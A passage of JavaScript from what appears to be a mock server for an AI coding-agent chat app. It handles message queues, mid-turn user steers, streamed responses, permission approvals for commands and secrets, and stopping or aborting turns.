  [rec.sendNow, rec.steers, rec.followups].flatMap((list) => list.filter((w) => !w.author && !w.given).map((w) => ({ list, w })));
/** Claude Code is given what the user says once it writes nothing: in the chat's history from then on (`w.given`), and
 *  `unread` until it takes it up. */
function give(rec) {
  if (LEGACY_QUEUE || !rec.turn || rec.turn.writes() || rec.info.model.provider !== 'claude-code' || !spokenTo(rec.info)) return;
  const rows = rec.steers.filter((w) => !w.author && !w.given);
  if (!rows.length) return;
  for (const w of rows) {
    w.given = true;
    rec.info.unread = [...rec.info.unread ?? [], addEntry(rec, { kind: 'user', content: w.content, client_id: w.client_id }).seq];
  }
  emitSession(rec);
  emitQueue(rec);
  return true;
}
function takenUp(rec) {
  if (rec.info.unread) delete rec.info.unread;
}
const queueText = (content) => textOf(content.filter((c) => c.type === 'text' && !c.text.startsWith('[Attached ')));
function queueFiles(content) {
  const files = [];
  for (let i = 0; i < content.length; i++) {
    const c = content[i];
    if (c.type === 'image') {
      const note = content[i + 1];
      files.push(note?.type === 'text' && note.text.startsWith('[Attached image: ') ? [c, content[++i]] : [c]);
    } else if (c.type === 'text' && c.text.startsWith('[Attached ') && !c.text.startsWith(BY_NAME)) files.push([c]);
  }
  return files;
}
/** What was picked with "@" (queues.rs `BY_NAME`, `names_in`): it goes with the words. */
const BY_NAME = '[Attached by name]\n';
function namesIn(content, text) {
  const part = content.find((c) => c.type === 'text' && c.text.startsWith(BY_NAME));
  const left = part?.text.slice(BY_NAME.length).split('\n').filter((l) => text.includes(l.slice(0, l.lastIndexOf(': '))));
  return left?.length ? [{ type: 'text', text: BY_NAME + left.join('\n') }] : [];
}
const queueRevision = (w) => String(w.revision ?? 0);
/** QueuedMessage[]: what is being sent now, the user's steers, then follow-ups (goals and reports never show). */
function queuedOf(rec) {
  return userQueue(rec).map(({ list, w }) => ({
    client_id: w.client_id, text: queueText(w.content), steer: list === rec.steers,
    ...(list === rec.sendNow ? { interrupt: true } : {}), attachments: queueFiles(w.content).length,
    ...(!LEGACY_QUEUE && !state.composer?.legacy_queue ? { edit_id: w.edit_id ??= hex(12) } : {}),
  }));
}
function queueItemById(rec, id) {
  const slot = userQueue(rec).find(({ list, w }) => list !== rec.sendNow && w.edit_id === id);
  if (!slot) throw notFound('that message is no longer queued');
  return slot.w;
}
/** The `index`-th message the user sees queued (engine queued_target) and the list it is in. */
function queuedSlot(rec, index, id) {
  const all = userQueue(rec);
  if (id != null && !LEGACY_QUEUE && !state.composer?.legacy_queue) {
    const slot = all.find(({ w }) => w.edit_id === id);
    if (!slot) throw notFound('that message is no longer queued');
    return slot;
  }
  if (!Number.isInteger(index) || index < 0 || index >= all.length) throw notFound('that message is no longer queued');
  return all[index];
}
const queuedTarget = (rec, index) => queuedSlot(rec, index).w;
const emitQueue = (rec) => broadcast({ type: 'queue_changed', session_id: rec.info.id, queued: queuedOf(rec) });
function snapshot(rec, since) {
  const entries = since == null ? rec.entries : rec.entries.filter((e) => e.seq > since);
  // engine.rs `subagents_of`: the chat's subagents as they are now (not the harness's helpers).
  const children = [...state.sessions.values()]
    .map((r) => r.info)
    .filter((i) => i.parent_id === rec.info.id && i.kind === 'subagent' && !i.internal)
    .sort((a, b) => a.created_at - b.created_at);
  const background = LEGACY_COMMANDS ? [] : [...rec.commands?.values() ?? []].map((c) => ({ call_id: c.call_id, name: 'bash', output: c.output }));
  return { history_revision: rec.historyRevision ?? 0, info: rec.info, entries, ...(background.length && { background }), ...(rec.turn ? { streaming: rec.turn.streaming() } : rec.doing && rec.info.status === 'running' ? { streaming: rec.doing } : {}), approvals: rec.approvals.map((a) => agedApproval(a)), queued: queuedOf(rec), children };
}

// ─── agent turn simulation ──────────────────────────────────────────────────
const CANCELLED = Symbol('cancelled');
/** What a wait ends with when the user writes in the chat instead, and what the agent is told then (tools/mod.rs). */
const WROTE = Symbol('the user wrote in the chat instead');
const USER_SPOKE = 'The user sent a message while this was waiting: read and answer it first.';
const REPLIED_IN_CHAT = 'The user wrote in the chat instead, so this question is closed. Read their message first, then ask again only if it is still open.';
const STEER_PAUSE = 1200; // ms a steer waits before it is read at a step boundary, or before a thought or a command gives way to it
/** engine/listening.rs spoken_to: chats a person speaks in to a working agent. */
const spokenTo = (info) => !info.internal && (info.kind === 'chat' || (info.kind === 'channel' && !!info.bot_id));
const MUTATING = new Set(['bash', 'edit', 'write']);
/** How the agent acknowledges what was injected at a step: the user's steers, a goal note, subagent reports. */
function steerAck(taken) {
  const texts = [], thoughts = [];
  const user = taken.filter((w) => !w.author);
  if (user.length) {
    const said = stripMarkdown(user.map((w) => ownText(w.content)).join(' / ')) || 'the file you sent';
    texts.push(`Got it — adjusting: ${truncate(said, 160)}`);
    thoughts.push(`The user steered mid-turn: "${truncate(said, 120)}". Acknowledge it and fold it into what I do next.`);
  }
  const goal = taken.findLast((w) => w.author === 'goal');
  if (goal) {
    const g = textOf(goal.content).split('\n').slice(1).join(' ').trim();
    texts.push(g ? `Noted the goal: ${truncate(g, 160)}` : 'Noted: the session goal is cleared.');
    thoughts.push(g ? `The user set the session goal: "${truncate(g, 120)}". Keep working towards it.` : 'The user cleared the session goal.');
  }
  const names = taken.filter((w) => w.author?.startsWith('subagent:'))
    .map((w) => textOf(w.content).match(/^\[Report from subagent "([^"]*)"/)?.[1] ?? 'a subagent');
  if (names.length) {
    texts.push(names.length === 1 ? `The report from "${names[0]}" just came in; I'll take it into account.`
      : `Reports from ${names.map((n) => `"${n}"`).join(' and ')} just came in; I'll take them into account.`);
    thoughts.push(`Subagent report(s) arrived mid-turn (${names.join(', ')}). Fold them in without derailing the current step.`);
  }
  return { text: texts.join(' '), thinking: thoughts.join(' ') };
}
const summarizeCall = (c) => (c.name === 'bash' ? c.args.command : c.args?.path ? `${c.name} ${c.args.path}` : c.name);
function approvalFor(rec, call) {
  const mode = rec.info.permission;
  // `always` (tools: Approve { always }) asks whatever the chat's mode.
  if (mode === 'auto' && !call.approval?.always) return null;
  let a = call.approval ?? null;
  if (!a && mode === 'ask' && MUTATING.has(call.name)) a = { summary: summarizeCall(call), reason: 'This chat asks before every change and command' };
  // tools/bash.rs: a command naming a secret with `ask` is shown to the user first.
  // Listed bots use theirs without asking.
  const asks = call.name === 'bash' ? secretsUsedBy(call.args?.command, rec).filter(([, s]) => s.ask && !s.bots) : [];
  if (asks.length) {
    const list = asks.map(([n, s]) => (s.hosts.length ? `$${n} (for ${s.hosts.join(', ')})` : `$${n}`)).join(', ');
    const why = `ses ${list} from your passwords & keys`;
    a = { ...a, summary: a?.summary ?? summarizeCall(call), reason: a ? `${a.reason} and u${why}` : `U${why}`,
      more: [a?.more, 'The program it starts can send the value anywhere. The sites listed for it are not a network boundary.'].filter(Boolean).join('\n'),
      covers: [a?.covers, ...asks.map(([n]) => `every command that uses $${n}`)].filter(Boolean).join(' and '), short: a?.covers || asks.length > 1 ? 'both' : 'this password' };
  }
  if (a && rec.info.allowed?.some((g) => g.asked === a.summary)) return null;
  return a;
}

class Turn {
  constructor(rec, onFinish) {
    this.rec = rec;
    this.sid = rec.info.id;
    this.onFinish = onFinish;
    this.cancelled = false;
    this.pending = new Set();        // outstanding waits { cleanup, reject }
    this.approvalWaiters = new Map(); // approval id -> resolve(decision)
    this.phase = 'idle';             // 'stream' while a model response streams, 'tools' afterwards
    this.model = { ...rec.info.model };
    // Bot chats, duties and DMs speak as the session's bot; rooms pass `author` per step.
    this.author = rec.info.bot_id && botById(rec.info.bot_id) ? rec.info.bot_id : undefined;
    this.speaker = this.author;      // author of the current/last step
    this.parts = [];                 // streaming parts: {type,text} | {type:'tool_call',id,name,buf}
    this.runningTools = [];          // RunningTool
    this.pendingCalls = [];          // calls of the current batch without a tool_result yet
    // Steers (and parked harness notes) live on the record: `rec.steers`, injected at the next step.
  }
  wait(setup) {
    return new Promise((resolve, reject) => {
      if (this.cancelled) return reject(CANCELLED);
      const w = { reject, cleanup: null };
      w.cleanup = setup((v) => { this.pending.delete(w); resolve(v); });
      this.pending.add(w);
    });
  }
  sleep(ms) {
    return this.wait((done) => { const t = setTimeout(done, ms); return () => clearTimeout(t); });
  }
  /** The pause before a model that didn't answer is asked again: "Try now" ends it, and so does another model. */
  pause(ms) {
    return this.wait((done) => {
      const t = setTimeout(() => this.askNow?.(), ms);
      this.askNow = () => { clearTimeout(t); this.askNow = undefined; done(); };
      return () => clearTimeout(t);
    });
  }
  waitApproval(id) {
    // What was sent before it opened doesn't answer it.
    return this.unlessSpoken((done) => { this.approvalWaiters.set(id, done); return () => this.approvalWaiters.delete(id); }, [...this.rec.steers]);
  }
  /** `wait`, but a message of the user's ends it, with WROTE (tools/mod.rs Ear); one of the `earlier` only by "Read now". */
  unlessSpoken(setup, earlier) {
    return this.wait((done) => {
      const over = (v) => { clearInterval(ear); drop(); done(v); };
      const ear = setInterval(() => { if (this.spoken(earlier)) over(WROTE); }, 250);
      const drop = setup(over);
      return () => { clearInterval(ear); drop(); };
    });
  }
  resolveApproval(id, decision) {
    const done = this.approvalWaiters.get(id);
    this.approvalWaiters.delete(id);
    done?.(decision);
  }
  cancel() {
    this.cancelled = true;
    for (const w of this.pending) { w.cleanup?.(); w.reject(CANCELLED); }
    this.pending.clear();
  }
  streaming() {
    const content = this.phase !== 'stream' ? [] : this.parts.map((p) => {
      if (p.type !== 'tool_call') return { type: p.type, text: p.text };
      let args = {};
      try { args = JSON.parse(p.buf); } catch { /* incomplete */ }
      return { type: 'tool_call', id: p.id, name: p.name, arguments: args };
    });
    return { content, model: this.model, ...(this.speaker ? { author: this.speaker } : {}), running_tools: this.runningTools.map((r) => ({ ...r })) };
  }

  /** engine/claude_code.rs Doing::Writing: its answer or a call is on its way. */
  writes() {
    return this.phase === 'stream' && this.parts.some((p) => p.type === 'tool_call' || (p.type === 'text' && p.text.trim()));
  }
  /** Whether the user has said something the agent has not read. */
  spoken(earlier = []) {
    return !LEGACY_QUEUE && spokenTo(this.rec.info) && this.rec.steers.some((w) => !w.author && (w.readNow || !earlier.includes(w)));
  }
  /** engine/listening.rs cuts_in: what the user says takes the place of a thought or of waiting for a command after a
   *  moment, of what is being written only when they want it read now. `from`: when that began, if it did after them. */
  cutsIn(writing, from = 0) {
    return !LEGACY_QUEUE && spokenTo(this.rec.info) && this.rec.steers.some((w) =>
      !w.author && (w.readNow || (!writing && now() - Math.max(from, w.at ?? 0) >= STEER_PAUSE)));
  }
  /** What was said stays, and the model is asked again, with the message. */
  cutShort(spec) {
    const said = this.parts.filter((p) => p.type === 'text' && p.text.trim()).map((p) => ({ type: 'text', text: p.text }));
    broadcast({ type: 'stream_ended', session_id: this.sid });
    this.phase = 'tools';
    this.parts = [];
    if (said.length) addEntry(this.rec, { kind: 'assistant', content: said, model: this.model, usage: stepUsage(this.rec.info.context.tokens, tok(said[0].text), this.model), stop: 'tool_use', ...(this.speaker ? { author: this.speaker } : {}) });
    return this.step({ ...spec, thinking: undefined, thoughts: undefined, ...(said.length ? { text: '' } : {}) });
  }

  /**
   * One model response: stream_started → deltas → stream_ended → entry_added → tool calls.
   * `spec.author` / `spec.model` override the session's bot and model (room speakers).
   */
  async step(spec) {
    if (this.cancelled) throw CANCELLED;
    const rec = this.rec, sid = this.sid;
    let { thinking, text = '' } = spec;
    const author = spec.author ?? this.author;
    // A just-typed steer sits in the queue for a moment before the model "reads" it.
    const typed = rec.steers.filter((w) => !w.author && !w.readNow);
    if (typed.length) await this.sleep(Math.max(0, STEER_PAUSE - (now() - Math.max(...typed.map((w) => w.at ?? now())))));
    if (rec.steers.length) {
      const taken = rec.steers.splice(0);
      takenUp(rec);
      for (const w of taken) if (!w.given) addEntry(rec, { kind: 'user', content: w.content, client_id: w.client_id, ...(w.author ? { author: w.author } : {}) });
      rec.info.preview = computePreview(rec.entries);
      emitSession(rec);
      emitQueue(rec);
      const ack = steerAck(taken);
      text = [ack.text, text].filter(Boolean).join('\n\n');
      thinking = [ack.thinking, thinking].filter(Boolean).join(' ');
    }
    this.model = { ...(spec.model ?? rec.info.model) };
    this.speaker = author;
    this.phase = 'stream';
    this.parts = [];
    broadcast({ type: 'stream_started', session_id: sid, model: this.model, ...(author ? { author } : {}) });
    await this.sleep(randInt(200, 450));
    let index = 0;
    // `thoughts`: several reasoning parts, '' for one that only carries hidden reasoning (OpenAI-style),
    // null for an output item with nothing to show between them (the server keeps an empty text part
    // there; a device watching the stream sees a gap in the part numbers).
    const thoughts = spec.thoughts ?? (thinking ? [thinking] : []);
    for (const th of thoughts) {
      if (th === null) {
        this.parts.push({ type: 'text', text: '' });
        index++;
      } else if (th) {
        if (await this.streamText('thinking', index++, th, spec.pace)) return this.cutShort(spec);
      } else {
        this.parts.push({ type: 'thinking', text: '' });
        broadcast({ type: 'stream_delta', session_id: sid, delta: { part: 'thinking', index: index++, text: '' } });
        await this.sleep(120);
      }
    }
    if (text && await this.streamText('text', index++, text, spec.pace)) return this.cutShort(spec);
    const calls = (spec.calls ?? []).map((c) => ({ ...c, id: `call_${hex(6)}` }));
    for (const c of calls) if (await this.streamCall(index++, c)) return this.cutShort(spec);
    await this.sleep(randInt(60, 150));
    broadcast({ type: 'stream_ended', session_id: sid });
    const content = [];
    for (const th of thoughts) content.push(th === null ? { type: 'text', text: '' } : { type: 'thinking', text: th });
    if (text) content.push({ type: 'text', text });
    for (const c of calls) content.push({ type: 'tool_call', id: c.id, name: c.name, arguments: c.args });
    const usage = stepUsage(rec.info.context.tokens, 16 + tok(thoughts.join(' ')) + tok(text) + tok(JSON.stringify(calls.map((c) => c.args))), this.model);
    addSessionUsage(rec, usage);
    this.phase = 'tools';
    this.parts = [];
    this.pendingCalls = [...calls];
    addEntry(rec, { kind: 'assistant', content, model: this.model, usage, stop: calls.length ? 'tool_use' : 'stop', ...(author ? { author } : {}) });
    give(rec);
    const results = [];
    // A wait that ended for the user's message is the last thing this reply did: the calls after it are not run.
    for (const c of calls) results.push(results.some((r) => r.gave_way) ? this.notRun(c, 'Not executed: the user sent a message before this call began. Read and answer it first. What they asked for before still stands unless it says otherwise: then make this call again.') : await this.runTool(c));
    return results;
  }
  notRun(call, text) {
    this.complete(call, text, true, { stopped: true, not_run: true });
    return { call, denied: false, is_error: true, gave_way: true, text };
  }
  /** Works for `ms`, at it since `from`. True when the user's message ended the wait for it: a command after a moment, a `job` wait at once. */
  async works(call, ms, from, rt) {
    const until = now() + ms;
    do {
      await this.sleep(Math.max(0, Math.min(75, until - now())));
      if (rt?.stopped) return true;
      if (/^(bash|machines)$/i.test(call.name) ? this.cutsIn(false, from) : call.name === 'job' && call.args?.action === 'wait' && this.spoken()) return true;
    } while (now() < until);
  }
  /** Both return true when the user's message took its place. */
  async streamText(kind, index, text, pace) {
    const part = { type: kind, text: '' };
    this.parts.push(part);
    if (state.voiceBench && kind === 'text') {
      for (const [delay, chunk] of [[100, 'The moon keeps the same face toward us, which'], [700, ' is why we see the same craters.'], [900, ' Its far side still gets sunlight.']]) {
        await this.sleep(delay); part.text += chunk;
        broadcast({ type: 'stream_delta', session_id: this.sid, delta: { part: kind, index, text: chunk } });
      }
      return;
    }
    const cps = Array.from(text);
    const thinking = kind === 'thinking';
    const pieces = Math.min(30, Math.max(8, Math.ceil(cps.length / 14)));
    const big = cps.length > 4000;
    for (let pos = 0; pos < cps.length;) {
      // `pace` (the stream scenario) streams like a real model: ~token-sized chunks at a steady rate.
      // `pace.chunk` / `pace.delay` ([min, max] chars and ms, the flood scenario) stream big chunks fast.
      const n = pace?.chunk ? randInt(...pace.chunk) : pace ? randInt(2, 7) : thinking ? Math.ceil(cps.length / pieces) : big ? randInt(8, 24) : randInt(2, 8);
      const chunk = cps.slice(pos, pos + n).join('');
      pos += n;
      await this.sleep(pace?.delay ? randInt(...pace.delay) : pace ? Math.round((n / (thinking ? pace.think : pace.text)) * 1000)
        : thinking ? Math.round(1000 / pieces) : randInt(20, 35));
      const before = answers(this.parts);
      part.text += chunk;
      broadcast({ type: 'stream_delta', session_id: this.sid, delta: { part: kind, index, text: chunk } });
      if (!before && answers(this.parts)) emitSession(this.rec);
      if (this.cutsIn(!thinking)) return true;
    }
  }
  async streamCall(index, call) {
    const part = { type: 'tool_call', id: call.id, name: call.name, buf: '' };
    this.parts.push(part);
    const json = JSON.stringify(call.args);
    const big = json.length > 2000; // e.g. a 32-task `agent` call: a few seconds, not twenty
    for (let pos = 0; pos < json.length;) {
      const frag = json.slice(pos, pos + (big ? randInt(80, 160) : randInt(6, 18)));
      pos += frag.length;
      await this.sleep(randInt(15, 30));
      part.buf += frag;
      broadcast({ type: 'stream_delta', session_id: this.sid, delta: { part: 'tool_call', index, id: call.id, name: call.name, arguments: frag } });
      if (this.cutsIn(true)) return true;
    }
  }
  async runTool(call) {
    const rec = this.rec, sid = this.sid;
    if (call.name === 'bash' && isCatastrophic(call.args?.command)) {
      // Blocked in every permission mode, YOLO included, and never offered for approval.
      await this.sleep(150);
      this.complete(call, REFUSED_TEXT, true);
      return { call, denied: false, refused: true, is_error: true, text: REFUSED_TEXT };
    }
    const approval = approvalFor(rec, call);
    if (approval) {
      const request = { id: `apr_${hex(6)}`, call_id: call.id, tool: call.name, summary: approval.summary, reason: approval.reason, ...(approval.more ? { more: approval.more } : {}),
        covers: approval.covers ?? 'exactly this and nothing else', covers_short: approval.short ?? 'this again', ...(call.name === 'bash' ? { folder: rec.info.cwd } : {}), arguments: call.args, ...(approval.once ? { once: true } : {}) };
      approvalBorn.set(request, Date.now());
      approvalRule.set(request, approval);
      rec.approvals.push(request);
      broadcast({ type: 'approval_requested', session_id: sid, request: agedApproval(request) });
      // Sent once more when it can only be allowed once.
      setTimeout(() => {
        if (rec.approvals.includes(request)) broadcast({ type: 'approval_requested', session_id: sid, request: agedApproval(request) });
      }, GRANTS).unref();
      setStatus(rec, 'awaiting_approval');
      // respond_approval broadcasts approval_resolved and flips the status back to running.
      const decision = await this.waitApproval(request.id);
      if (decision === WROTE) {
        rec.approvals = rec.approvals.filter((a) => a !== request);
        broadcast({ type: 'approval_resolved', session_id: sid, request_id: request.id, decision: 'deny' });
        setStatus(rec, 'running');
        return this.notRun(call, 'Not done yet: the user wrote in the chat instead of answering. Read their message first. What they asked for before still stands unless it says otherwise: then make this call again.');
      }
      if (decision === 'dismissed') {
        const text = 'The pending approval was closed when a new message arrived. This is not a decline or Stop.';
        this.complete(call, text, true);
        return { call, denied: false, is_error: true, text };
      }
      if (decision === 'refused') {
        const text = 'Not performed: This chat is read-only now; the user can change its mode. Carry on with other allowed work, or ask in the chat what needs to change.';
        this.complete(call, text, true);
        return { call, denied: false, refused: true, is_error: true, text };
      }
      if (decision === 'deny') {
        this.complete(call, `The user declined this ${call.name} action. Don't retry it; carry on with other work or ask in the chat.`, true);
        return { call, denied: true, is_error: true };
      }
    }
    rec.info.steps += 1; // like the engine: counted as each call starts running
    emitSession(rec);
    if (call.name === 'bash') markSecretsUsed(call.args?.command);
    const rt = { call_id: call.id, name: call.name, output: '' };
    // (Not told to the client: since when, and for what.)
    Object.defineProperties(rt, { since: { value: now() }, args: { value: call.args }, stopped: { value: false, writable: true } });
    this.runningTools.push(rt);
    emitSession(rec);
    broadcast({ type: 'tool_started', session_id: sid, call_id: call.id, name: call.name });
    const exec = call.exec ?? {};
    let out = null; // { text, is_error, details, gave_way } from an async `exec.run(turn, call, rt)` hook
    if (exec.run) {
      await this.sleep(exec.duration ?? 200);
      out = await exec.run(this, call, rt);
    } else {
      const parts = [['', exec.chunks?.length ? randInt(150, 300) : exec.duration ?? 400], ...exec.chunks ?? []], from = now();
      for (const [i, [chunk, delay]] of parts.entries()) {
        if (await this.works(call, delay, from, rt)) { out = rt.stopped ? this.stopped(rt) : this.leave(call, rt, parts.slice(i)); break; }
        if (i) this.toolOutput(rt, chunk);
      }
    }
    exec.effect?.(rec);
    this.runningTools = this.runningTools.filter((r) => r !== rt);
    const text = out?.text ?? exec.text ?? (rt.output.trimEnd() || '(no output)');
    const is_error = out ? !!out.is_error : !!exec.is_error;
    this.complete(call, text, is_error, out?.details ?? exec.details);
    return { call, denied: false, is_error, text, gave_way: !!out?.gave_way };
  }
  /** The person stopped this one command, not the turn (tools/bash.rs `format_result`, `killed_text`, `STOPPED_ALONE`). */
  stopped(rt) {
    const ms = now() - rt.since, id = `job-${hex(4)}`, body = rt.output.trimEnd();
    return { text: `${body ? `${body}\n` : '(no output) '}[killed · ${(ms / 1000).toFixed(1)}s]\nStopped \`${id}\`; cleanup checked 2 known processes, with none still running. Cleanup is best-effort. A daemon that cleared its environment and detached before observation may escape.\nThe user stopped this command, not your work: go on, and don't start it again unless they ask for it.`,
      is_error: true, details: { stopped: true, by: 'person', job_id: id, cleanup_pending: false, exit_code: -9, duration_ms: ms } };
  }
  /** What the agent waited for goes on without it: a command as a background job (tools/bash.rs hand_off), with the rest of its `parts`. */
  leave(call, rt, parts) {
    if (call.name === 'job') return { text: `${call.args.id} is still running.\n${USER_SPOKE}`, gave_way: true };
    const id = `job-${hex(4)}`, s = Math.round((now() - rt.since) / 1000);
    goesOn(this.rec, call, { since: rt.since, output: rt.output, parts, code: call.exec?.is_error ? 1 : 0 });
    return { text: `${rt.output}[running · ${s}.0s]\nThe command is still running after ${s}s and continues as background job \`${id}\`. Use \`job\` to wait for it, read new output, or kill it.\n${USER_SPOKE}`, details: { job_id: id, background: true }, gave_way: true };
  }
  toolOutput(rt, chunk) {
    rt.output += chunk;
    broadcast({ type: 'tool_output', session_id: this.sid, call_id: rt.call_id, chunk });
  }
  complete(call, text, is_error, details) {
    this.pendingCalls = this.pendingCalls.filter((c) => c !== call);
    addEntry(this.rec, { kind: 'tool_result', call_id: call.id, tool: call.name, content: [{ type: 'text', text }], is_error, ...(details !== undefined ? { details } : {}) });
  }
}

/** Tool results for calls left dangling by a server restart ("interrupted"). */
function resolveDangling(rec) {
  const last = rec.entries.findLast((e) => e.kind === 'assistant');
  if (!last) return;
  const done = new Set(rec.entries.filter((e) => e.kind === 'tool_result' && e.seq > last.seq).map((e) => e.call_id));
  for (const p of last.content) {
    if (p.type === 'tool_call' && !done.has(p.id)) {
      addEntry(rec, { kind: 'tool_result', call_id: p.id, tool: p.name, content: [{ type: 'text', text: 'Outcome unknown: the server restarted while this call was running. Check the current state before retrying.' }], is_error: true });
    }
  }
}
function beginTurn(rec, content, { scenario, onFinish, author, client_id, given } = {}) {
  resolveDangling(rec);
  takenUp(rec);
  if (!given) addEntry(rec, { kind: 'user', content, client_id, ...(author ? { author } : {}) });
  const text = ownText(content); // scenarios see what the user typed, not the attached files
  const fallback = attachmentsIn(content)[0]?.name ?? 'Image';
  if (!rec.info.title.trim()) rec.info.title = titleFrom(text || fallback);
  if (rec.untitled) { rec.info.title = titleFrom(text || fallback); rec.untitled = false; } // private chats, titled locally
  rec.info.preview = computePreview(rec.entries);
  rec.info.status = 'running';
  emitSession(rec);
  startTurn(rec, text, scenario, onFinish);
}
/** Somebody picked an AI that was only found: it is like any other now. */
function picked(prov) {
  if (!prov?.found) return false;
  delete prov.found;
  broadcast({ type: 'providers_changed' });
  return true;
}
function startTurn(rec, text, scenario, onFinish) {
  if (rec.info.kind === 'job') {
    const run = (state.jobRuns ?? []).find((r) => r.session_id === rec.info.id);
    const job = run && state.jobs.find((j) => j.id === run.job_id);
    if (job) {
      run.outcome = 'running';
      delete run.ended_at;
      if (job.last_session === run.session_id) {
        job.last_status = 'running';
        delete job.last_end;
        broadcast({ type: 'job_updated', job });
      }
      onFinish = (outcome) => jobRunEnded(job, run, outcome === 'ok' ? 'ok' : outcome === 'aborted' ? 'stopped' : 'error');
    }
  }
  // The first chat on one that was only found is its pick, and new chats use the same model.
  if (rec.info.model && picked(state.providers.find((x) => x.id === rec.info.model.provider))) state.serverInfo.default_model ??= rec.info.model;
  const turn = new Turn(rec, onFinish);
  rec.turn = turn;
  const run = scenario ?? (state.voiceBench && text.includes('moon') ? turn => turn.step({ text: 'The moon keeps the same face toward us, which is why we see the same craters. Its far side still gets sunlight.' }) : pickScenario(text, rec));
  (async () => {
    try {
      await turn.sleep(randInt(250, 600));
      await run(turn, text, rec);
      while (rec.steers.length) {
        const notesOnly = rec.steers.every((w) => w.author);
        await turn.step({
          thinking: 'Something arrived after my last answer; make sure it is reflected before ending the turn.',
          text: notesOnly ? 'Nothing above needs redoing.'
            : "I've folded that in. Nothing above needs redoing, and I'll take it into account for the remaining work. Tell me if you want me to act on it right away.",
        });
      }
      finishTurn(rec, turn);
    } catch (err) {
      if (err === CANCELLED || turn.cancelled) return;
      if (err?.turnFailed) { // the engine's Outcome::Failed: an error notice, status error
        rec.turn = null;
        addEntry(rec, { kind: 'notice', level: 'error', text: err.turnFailed });
        setStatus(rec, 'error');
        turn.onFinish?.('error');
        return;
      }
      console.error('[mock] turn crashed:', err);
      rec.turn = null;
      addEntry(rec, { kind: 'notice', level: 'error', text: `Mock server error: ${err.message}` });
      setStatus(rec, 'error');
      turn.onFinish?.('error');
    }
  })();
}
/** The turn ended normally: run the next follow-up, a pending subagent summary, or go idle; then tell `onFinish`. */
function finishTurn(rec, turn) {
  rec.turn = null;
  turn.phase = 'idle';
  rec.info.updated_at = now();
  rec.info.preview = computePreview(rec.entries);
  const said = [...rec.entries].reverse().find((e) => e.kind === 'user' && !e.author);
  if (said && /\bremember\b/i.test(textOf(said.content))) later(300, () => startMemoryReview(rec, textOf(said.content)));
  if (rec.sendNow.length) handOff(rec);
  else if (rec.followups.length) drainQueue(rec);
  else if (!maybeSummarize(rec)) setStatus(rec, 'idle');
  turn.onFinish?.('ok');
}
function drainQueue(rec) {
  const w = rec.followups.shift();
  emitQueue(rec);
  addEntry(rec, { kind: 'user', content: w.content, client_id: w.client_id, ...(w.author ? { author: w.author } : {}) });
  rec.info.preview = computePreview(rec.entries);
  rec.info.status = 'running';
  emitSession(rec);
  startTurn(rec, ownText(w.content));
}
function abortTurn(rec, { handoff = false, next = false } = {}) {
  const turn = rec.turn;
  if (!turn) {
    if (rec.compactTimer) { clearTimeout(rec.compactTimer); rec.compactTimer = null; setStatus(rec, 'idle'); }
    // Work that `mock_state` made up ends like any other.
    else if (rec.says && AT_WORK.has(rec.info.status)) { delete rec.says; setStatus(rec, 'idle'); }
    return;
  }
  turn.cancel();
  rec.turn = null;
  rec.info.updated_at = now();
  const sid = rec.info.id;
  if (turn.phase === 'stream') {
    broadcast({ type: 'stream_ended', session_id: sid });
    const content = turn.parts.filter((p) => p.type !== 'tool_call' && p.text).map((p) => ({ type: p.type, text: p.text }));
    const usage = stepUsage(rec.info.context.tokens, content.reduce((n, p) => n + tok(p.text), 0), turn.model);
    addSessionUsage(rec, usage);
    addEntry(rec, { kind: 'assistant', content, model: turn.model, usage, stop: 'aborted', ...(turn.speaker ? { author: turn.speaker } : {}) });
  }
  for (const req of rec.approvals) broadcast({ type: 'approval_resolved', session_id: sid, request_id: req.id, decision: 'deny' });
  rec.approvals = [];
  for (const call of turn.pendingCalls) {
    // core's foreground bash keeps is_error for the model and marks a user stop in details.
    const stopped = call.name === 'bash';
    addEntry(rec, { kind: 'tool_result', call_id: call.id, tool: call.name, content: [{ type: 'text', text: stopped ? '[stopped]' : 'Aborted by user' }], is_error: true,
      ...(stopped && { details: { exit_code: null, stopped: true } }) });
  }
  turn.pendingCalls = [];
  turn.runningTools = [];
  turn.phase = 'idle';
  // Like the engine: a stopped turn ends with its own line.
  if (!handoff) addEntry(rec, NOTICE('info', 'Stopped.'));
  const steers = handoff ? [] : rec.steers.splice(0);
  if (steers.length) {
    // Never lose what the user typed: un-injected steers become the first follow-ups (like the engine).
    rec.followups.unshift(...steers.filter((w) => !w.author));
    // Parked harness notes (goal, subagent reports) land now, as they would on an idle session.
    for (const w of steers.filter((x) => x.author)) addEntry(rec, { kind: 'user', content: w.content, author: w.author });
    emitQueue(rec);
  }
  rec.info.preview = computePreview(rec.entries);
  // `next`: the user's own waiting words start a turn right after this Stop; the chat stays busy.
  if (!handoff && !next) setStatus(rec, rec.bridgedHelper ? 'interrupted' : 'idle');
  turn.onFinish?.('aborted');
}

let LEGACY_QUEUE = !!process.env.MOCK_LEGACY_QUEUE;
let LEGACY_JOBS = !!process.env.MOCK_LEGACY_JOBS;
/** A server from before plain reminders, `@once` and the last day of a month. */
let LEGACY_REMINDERS = !!process.env.MOCK_LEGACY_REMINDERS;
const STOP_PAUSE = 400; // ms the agent takes to stop for a "send now" (its card shows it is being sent)
function stopChat(p, all) {
  const rec = getRec(p);
  // engine.rs Request::Abort: one of Claude Code's subagents stops alone (`stop_task`); its chat's turn goes on.
  if (rec.info.parent_call && !rec.turn && !state.slots.queue.some((w) => w.id === rec.info.id)) {
    if (rec.info.status === 'running' || rec.info.status === 'awaiting_approval') {
      rec.info.status = 'interrupted';
      emitSession(rec);
    }
    return null;
  }
  const active = [...state.sessions.values()]
    .filter((c) => c.info.parent_id === rec.info.id && c.info.kind === 'subagent' && !c.info.internal
      && (c.turn || ['running', 'awaiting_approval'].includes(c.info.status) || state.slots.queue.some((w) => w.id === c.info.id)))
    .sort((a, b) => a.info.created_at - b.info.created_at);
  if (!all && (rec.turn?.foregroundHelpers || active.some(c => c.info.parent_call))) {
    throw new RpcError('busy', 'Stopping now also ends any running helpers, background commands, or bot handoffs in this chat.', 'stop_all_required');
  }
  const helpers = all ? active : [];
  // Claude's watch-only helpers end with its interrupted parent turn too.
  for (const child of helpers.filter((c) => c.info.parent_call)) {
    child.info.status = 'interrupted';
    emitSession(child);
  }
  // engine/turn_end.rs: Stop ends what the agent is doing, never what the user said to it
  // meanwhile. Their waiting steers, then anything being sent now, start the next turn in
  // that order; what was queued for after the turn stays a card.
  // (An older server parked them all as cards: MOCK_LEGACY_QUEUE keeps doing that.)
